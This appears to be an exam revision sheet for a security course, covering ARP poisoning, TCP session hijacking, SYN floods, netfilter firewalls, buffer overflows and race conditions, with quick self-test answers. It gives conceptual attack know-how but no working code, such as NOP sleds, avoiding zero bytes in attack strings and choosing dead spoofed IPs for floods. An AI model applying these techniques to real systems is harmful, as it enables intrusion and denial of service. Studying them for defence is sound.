- "Write a snippet" (ARP/TCP spoof, iptables, the fix): memorize the **shape**, right fields in the right places, not exact bytes.
- "Is this a race / safe / true-false": name the **pattern** (TOCTOU, unchecked copy, path-vs-fd, stateless-vs-stateful) and give one reason.
- Countermeasure questions: say **which step** of the attack it breaks, and whether it cures or just contains.
- "Which hooks / what order": trace the **packet's path** first, then read off the hooks; order functions by priority (lowest first).
- Field-value questions (ARP header, hijack seq/ack, attack-string offset): write the **arithmetic**, don't guess.

**Keep straight (easy-to-confuse pairs)**

- **RST kills SSH, hijack does not** (header plaintext vs payload integrity-checked).
- **Least privilege fixes TOCTOU, not buffer overflow** (injected code calls `setuid(0)` back).
- **Forwarding ON = watch, OFF = modify.**
- **NF_ACCEPT = next hook, not final**; DROP is final.
- **Seq exact, ack loose** in a hijack.
- **UDP: keeps boundaries, amplifies, no RST. TCP: byte stream, no amplification, has RST.**
- **Safe functions cure; ASLR/canary/NX contain.**
- **Live spoofed IP = bad** (it RSTs and frees the slot); **dead IP = good** for a flood.

**One-line flaw per topic (say this first)**

- ARP: caches any reply, no sender check.
- TCP: trusts sniffable/guessable sequence numbers.
- Firewall: stateless rules open holes for return traffic.
- Overflow: unbounded copy into a Set-UID-root stack buffer.
- Race: file's target changes between check and use.

**Rapid-fire self-test (cover the answers)**

- ARP reply opcode? → **2** (request is 1).
- Why does a gratuitous ARP need no request? → it's an unsolicited reply (op=2), and hosts cache it anyway.
- MITM forwarding on vs off? → **on = observe, off = modify** (you become the only path).
- You sniff but see only your own traffic — why? → switch, not hub; you need ARP poisoning or a span port.
- Hijack: which number must be exact, which loose? → **seq exact, ack within window**.
- RST or hijack to drop an SSH session? → **RST** (header is plaintext); hijack fails (payload is MAC'd).
- SYN flood uses a live or dead spoofed IP? → **dead** (a live one RSTs and frees the slot).
- What does a SYN cookie avoid storing? → the half-open connection state (it's encoded in the ISN).
- Netfilter hook order for a forwarded packet? → PREROUTING → FORWARD → POSTROUTING.
- Locally delivered packet's hooks? → PREROUTING → INPUT (out: OUTPUT → POSTROUTING).
- NF_ACCEPT means? → **pass to the next hook**, not "final accept"; DROP is final.
- Why do two stateless rules leak? → return traffic has no matching allow, so you open a wide hole for it.
- Stateful fix for that? → `conntrack` ESTABLISHED,RELATED — one rule covers all replies.
- Buffer overflow overwrites what to hijack control? → the **saved return address** above the buffer.
- Why a NOP sled? → you don't know the exact landing address; any NOP slides into shellcode.
- Why no zero byte in the attack string? → `strcpy` stops at `\0` and truncates the payload.
- Set-UID shellcode's first call, and why? → `setuid(0)` — the shell may have dropped the saved UID.
- Does growing the stack upward fix overflow? → **no**; copy still runs off the buffer's end.
- ASLR/canary/NX — cure or contain? → **contain**; only bounded copies cure.
- TOCTOU race window is between? → the **check** (access/stat on a path) and the **use** (open on that path).
- Fix that stays safe across the window? → operate on the **fd** (open once, then `fstat`), not the path.
- Does an advisory lock close the window? → **no**; the attacker's program need not honor it.
- Least privilege — which bug does it blunt, which not? → blunts **TOCTOU**; not overflow (injected code calls `setuid(0)` back).
